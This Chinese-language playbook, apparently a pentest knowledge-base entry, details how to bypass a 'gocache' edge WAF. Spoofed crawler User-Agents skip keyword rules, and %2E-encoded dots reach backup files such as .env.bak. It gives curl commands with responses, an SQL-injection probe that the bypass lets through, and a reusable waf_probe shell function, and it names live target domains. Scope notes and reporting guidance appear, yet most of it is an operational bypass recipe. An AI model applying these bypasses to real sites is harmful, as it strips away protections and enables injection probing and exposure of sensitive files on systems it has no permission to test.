# gocache 边缘 WAF 双档拦截与单变量绕过（通用打法）

## 0. 适用面与识别

目标只有**一层**边缘防护，且该层对两类不同触发原因返回**两种完全不同的拦截响应**，各有一个单变量绕过。先做指纹，再决定用哪一招。

指纹（同时出现即为本类）：
- 响应头 `server: gocache`
- 拦截时 `set-cookie: acw_tc=<hex>...; path=/; HttpOnly; Max-Age=1800`
- deny 页档的 body 引第三方脚本，形如
  `<head><script async="async" type="text/javascript" src="https://<第三方 deny 页脚本域>/.../edge/html/prod/deny/deny-errorpage.js"></script>`
- 放行到后端时多出后端标记头：本族为 `x-saas-server-id: <实例id>|<hash>`，同族另一条线为 `X-Env-Go-Biz-*: 0`

### 两档对照表

| 档位 | 触发原因 | 拦截响应指纹 | 单变量绕过 |
|---|---|---|---|
| 档 1「关键字档」 | URL / 参数里出现规则关键字：`actuator/env`、`heapexport`、`threadexport`、`shutdown`、`jolokia`、`logfile`、`phpinfo`、SQL 注入特征（`' OR '1'='1`）等 | `HTTP/2 403` + `content-length: 13` + body `403 forbidden`，**无** `x-saas-server-id`，带 `acw_tc` | 只改 `User-Agent` 为爬虫 UA |
| 档 2「deny 页档」 | 路径命中备份/敏感文件扩展名规则：`.env.bak`、`config.php.bak`、`.DS_Store`、`*.old`、`*.BAK`、`*.bak?x=1` | `HTTP/2 502` + `content-length: 1178` + body 为第三方 `deny-errorpage.js` 页，**无** `x-saas-server-id` | 只把路径中的点号写成 `%2E` |

**两档互不通用**（关键，别浪费时间）：
- UA 伪造对 deny 页档**无效**：`curl` / `Googlebot` / `bingbot` / `YandexBot` 四 UA 打 `/.env.bak` 一律 502/1178。
- 点号编码对关键字档**无效**：关键字仍在 URL 里，换编码不改变命中。

**判「是否进水（到达生产后端）」只看后端头**，不要只看状态码：
- 档 1 的 403/13B 与后端 openresty 自带的 404/150B 都是「短响应」；
- 档 2 的 502/1178B 与后端真实 502 也会混；
- 唯一稳定判据 = 响应头是否出现 `x-saas-server-id`（本族）或 `X-Env-Go-Biz-*`（同族 /hall/api 线）。

> 易误判提示：同站族另一条已知结论是「403/13B = 头族不完整伪阴性，补齐头族即 200」（kb#27382，边缘为 ESA/Swift，带 `X-Swift-Error: orig response 4XX error`、`Server: ESA`）。**本文这档 403/13B 是 WAF 关键字拦截**，特征是 `server: gocache` + `acw_tc` + body 恰好 `403 forbidden`（13 字节），补齐头族无效、换爬虫 UA 才有效。两者先看 `Server` 头区分，再决定走「补头族」还是「换 UA」。

## 1. 前置条件

- 零账号、零 Cookie、零凭据；纯 GET / 空 body 即可完成定性与绕过验证。
- **必须直连**：`curl -sk --noproxy '*' --http2`（python 用 `requests.Session().trust_env=False` 或 `urllib ProxyHandler({})`）。走本机/平台 mitm 代理会改写 `User-Agent` 与头序，是本案**第一大假阴性来源**。
- 建议带站点自身的标识头（本族为 `SiteCode: <siteCode>`），否则部分叶会被业务门 410099 拦，造成第二种假阴性。
- 串行、单发、间隔 ≥2s，不重试（该边缘对高频有额外限速，会叠加出第三种状态码）。

## 2. 档 1：伪造爬虫 UA 穿透关键字档（决定性单变量 A/B）

```bash
HOST='<网关域>'; SC='<siteCode>'
UA_BOT='Googlebot/2.1 (+http://www.google.com/bot.html)'

# A) 基线（curl 默认 UA）——被关键字档拦下
curl -sk --noproxy '*' --http2 -H "SiteCode: $SC" \
  "https://$HOST/actuator/env" -D - -o /dev/null
#  HTTP/2 403
#  content-length: 13
#  set-cookie: acw_tc=...;path=/;HttpOnly;Max-Age=1800
#  server: gocache
#  【无】x-saas-server-id
#  body: 403 forbidden

# B) 同一请求，只把 UA 换成爬虫——整段跳过 WAF，直抵 openresty
curl -sk --noproxy '*' --http2 -H "SiteCode: $SC" -A "$UA_BOT" \
  "https://$HOST/actuator/env" -D -
#  HTTP/2 404
#  content-length: 150
#  content-type: text/html
#  x-saas-server-id: <实例id>|<hash>   ← 出现即证明进了生产后端
#  server: gocache
#  body: <html><head><title>404 Not Found</title></head>...openresty
```

单变量成立的三要件：
1. 除 `User-Agent` 外 URL / 头 / 方法完全一致；
2. 403/13B → 非 403，且 `x-saas-server-id` 从「无」变「有」；
3. **反向复测**：换回 `curl/x.y` 或空 UA 立即回到 403/13B。

### 实测放行 / 仍拦清单（本档，2026-11 实测）

放行（403/13B → 404/150 且出现后端头）：
- `Googlebot/2.1 (+http://www.google.com/bot.html)`
- `Mozilla/5.0 (compatible; bingbot/2.0; +http://www.bing.com/bingbot.htm)`
- `YandexBot/3.0; +http://yandex.com/bots`
- `facebookexternalhit/1.1`
- `Googlebot-Image/1.0`

仍拦（保持 403/13B）：
- `curl/8.x`
- 空 UA
- 普通浏览器 UA（`Chrome/131` 桌面串）
- `Baiduspider`（注意：**不是所有爬虫 UA 都放行**，别拿百度蜘蛛当万能钥匙）

同法一次性可验证的命中集（全部 403/13 → 404/150 + 后端头出现）：
`/actuator/env`、`/actuator/refresh`、`/actuator/heapexport`、`/actuator/threadexport`、`/actuator/shutdown`、`/actuator/jolokia`、`/actuator/logfile`、`/phpinfo.php`。

## 3. 档 2：点号 %2E 编码穿透 deny 页档

```bash
HOST='<网关域>'; SC='<siteCode>'

# A) 基线——被 deny 页档拦下（502/1178）
curl -sk --noproxy '*' --http2 -H "SiteCode: $SC" \
  "https://$HOST/.env.bak" -D -
#  HTTP/2 502
#  content-length: 1178
#  server: gocache
#  【无】x-saas-server-id
#  body: <head><script async="async" ... src="https://<第三方 deny 页脚本域>/.../deny/deny-errorpage.js"></script>...

# B) 同一请求，仅把点号写成 %2E——直抵生产后端
curl -sk --noproxy '*' --http2 -H "SiteCode: $SC" \
  "https://$HOST/.env%2Ebak" -D -
#  HTTP/2 404
#  content-length: 150
#  x-saas-server-id: <实例id>|<hash>
#  body: openresty 404 页
```

同族命中集（均 502/1178 → `%2E` 后 404/150 + 后端头出现）：
`/.env.bak`、`/config.php.bak`、`/.DS_Store`（也可 `/.DS%5FStore`）、`*.old`、`*.BAK`、`*.bak?x=1`。

要点：
- `%2E` 与 `%2e` 等价（大小写不敏感）；写成裸 `.` 立即回到 502/1178。
- 某些客户端（requests / 浏览器 / HAR 重放工具 / 部分反代）会自动解码 `%2E`，必须用原始路径发送；curl 默认保留，加 `--path-as-is` 更稳。
- **该档 UA 伪造完全无效**（curl / Googlebot / bingbot / YandexBot 四 UA 一律 502/1178），别把两档混着试。

## 4. 必须做的两个对照（否则结论不可信）

### 4.1 反证：伪造 UA 不会把请求路由到另一个后端 / 另一份缓存

同一业务接口、同一头族、仅改 UA：

```
GET /hall/api/gohal/getSysInfo?siteCode=<n>&os_type=4&currency=CNY
  User-Agent: curl/8.x        → 200 / 8420B / x-env-go-biz-gohal-server: 0 / x-saas-server-id: <A>|<hashA>
  User-Agent: Googlebot/2.1   → 200 / 8420B / x-env-go-biz-gohal-server: 0 / x-saas-server-id: <B>|<hashB>
```

两发 body 逐字段相同（含同一 `data.token` 静态游客 token、`registermode`），仅时间字段秒级不同 ⇒ **同一台生产后端、同一套业务数据**，UA 只改变 WAF 判定，不改变路由。这一步是排除「伪造 UA 被分流到别的后端/缓存」的唯一硬证据。

### 4.2 阴性对照：无关键字不触发拦截（排除「通配 200 / 统一拦截」）

- 随机路径 `/zzq_rnd_<random>`：两种 UA 均 `404/150` + 后端头（不是通配 200，也不是统一拦截）。
- 无关键字路径 `/actuator/envx`、`/actuator/beans`、`/actuator/loggers`、`/actuator`、`/actuator/health`、`/actuator/info`、`/actuator/configprops`、`/actuator/mappings`、`/actuator/prometheus`、`/debug/pprof/*`、`/debug/vars`、`/metrics`、`/jolokia/list`、`/h2-console`、`/manager/html`、`/swagger-ui/index.html`、`/v3/api-docs`、`/env`、`/heapexport`：两种 UA 均 404/150。
  ⇒ 说明「绕过 UA 没有让任何调试端点复活」，被放行的只是请求形态，不是功能。**绕过 ≠ 漏洞，绕过只是拿回可观测性。**

## 5. 绕过的真实危害（写报告时的正确表述）

WAF 关键字规则被整段跳过之后，**被 WAF 挡住的验证特征面重新变成可迭代的**：

```
# 带 SQL 特征的 query —— curl UA：WAF 直接拦，验证者零反馈
GET /hall/api/gohal/getSysInfo?siteCode=1522%27%20OR%20%271%27%3D%271
  curl UA      → 403 / 13B / 无后端头
# 同 URL 只换 UA —— 拿到真实后端业务响应，可以继续迭代/判错
  Googlebot UA → 200 / 125B / 有 x-saas-server-id
                 {"code":0,...,"err_code":41000,"msg":"Failed to obtain server, please try again(error: ...)"}
```

据此可正确描述危害：
- 对 `/actuator/*`、`/phpinfo.php` 一类**路径关键字**：WAF 掩盖了「端点本来就不存在（后端 404）」的事实，绕过只把 403 变成 404，**不产生新端点**；
- 对**注入/穿越类 payload**：WAF 原本让攻击者「零反馈」，绕过之后每条 payload 都能拿到真实后端响应（业务错误码、长度、时序），WAF 对注入探测**完全失效**；
- 结论写「WAF 规则对被拦下的路径（actuator 族、备份文件族、注入特征 query）完全失效」是成立的；写「WAF 绕过 → 命令执行 / 拿权限」则是过度声称。

## 6. 失败时的常见原因（按命中率排序）

1. **走了代理**：平台/本机 mitm 代理会改写 `User-Agent` 与头序，导致爬虫 UA 不生效或关键字档不触发。改 `--noproxy '*'`。
2. **没带站点标识头**：该族网关按 `SiteCode` / `domain` 路由，缺了会先被业务门（如 `err_code=410099/41002006`）拦，误判成「绕过失败」。
3. **拿 Baiduspider 或普通浏览器 UA 试档 1**：本档放行名单是 Googlebot / bingbot / YandexBot / facebookexternalhit 系，浏览器串与 Baiduspider 仍被拦。
4. **客户端自动解码 `%2E`**：requests / 浏览器 / HAR 重放会把 `%2E` 还原成 `.`，必须确认线上实际发出的是编码形态（`curl --path-as-is` 或抓包核对）。
5. **用状态码当唯一判据**：403/13B、404/150B、502/1178B 在不同档位会重码；只认后端头（`x-saas-server-id` / `X-Env-Go-Biz-*`）。
6. **两档招式用反**：UA 打 `.bak`、编码打 `actuator` 都无效，先看拦截响应的 `content-length`（13 vs 1178）判断落在哪一档。

## 7. 一次性探针（保存为 shell 函数，换 HOST 即用）

```bash
waf_probe() {
  local HOST="$1" SC="${2:-}" UABASE=(-H "SiteCode: $SC")
  local BOT='Googlebot/2.1 (+http://www.google.com/bot.html)'
  bang() { curl -sk --noproxy '*' --http2 "${UABASE[@]}" -o /dev/null \
             -w '%{http_code}|%{size_download}|%{header_json}' "$1" 2>/dev/null; }
  # 档1：基线 vs 爬虫 UA
  echo "[tier1 base ] $(bang "https://$HOST/actuator/env"      | cut -c1-40)"
  echo "[tier1 bot  ] $(curl -sk --noproxy '*' --http2 "${UABASE[@]}" -A "$BOT" \
             -o /dev/null -w '%{http_code}|%{size_download}' "https://$HOST/actuator/env")"
  # 档2：基线 vs %2E
  echo "[tier2 base ] $(curl -sk --noproxy '*' --http2 "${UABASE[@]}" \
             -o /dev/null -w '%{http_code}|%{size_download}' "https://$HOST/.env.bak")"
  echo "[tier2 enc  ] $(curl -sk --noproxy '*' --http2 "${UABASE[@]}" \
             -o /dev/null -w '%{http_code}|%{size_download}' "https://$HOST/.env%2Ebak")"
}
# 读法：13 字节 = 关键字档；1178 字节 = deny 页档；150 字节 = 已到后端 openresty。
```

完整响应头请用 `-D -` 落盘后 `grep -iE 'x-saas-server-id|x-env-go-biz|content-length|server|acw_tc'` 核对，不要靠肉眼扫。

## 8. 实例（本次来源）

- 目标：`https://b237jdre1r.apeir820hd465.xyz`（siteCode 1522）；备用同构网关 `https://8dsel58ivr.apeir820hd464.xyz` 逐项复现一致（`/actuator/env` curl 403/13 → Googlebot 404/150；SQL 特征 query curl 403/13 → Googlebot 200/125）。
- 时间：2026-11-12 21:34–21:52 UTC，执行机 Linux，curl 8.18.0，全程 `-sk --noproxy '*' --http2`，串行单发间隔 ≥2.2s，零凭据、仅 GET / 空 body。
- 边界与合规：未请求 `/debug/pprof/profile`、未请求 `/actuator/shutdown`、未下载 `heapexport`、未做任何口令尝试、未建号、未向 deny 页中出现的第三方域发任何请求。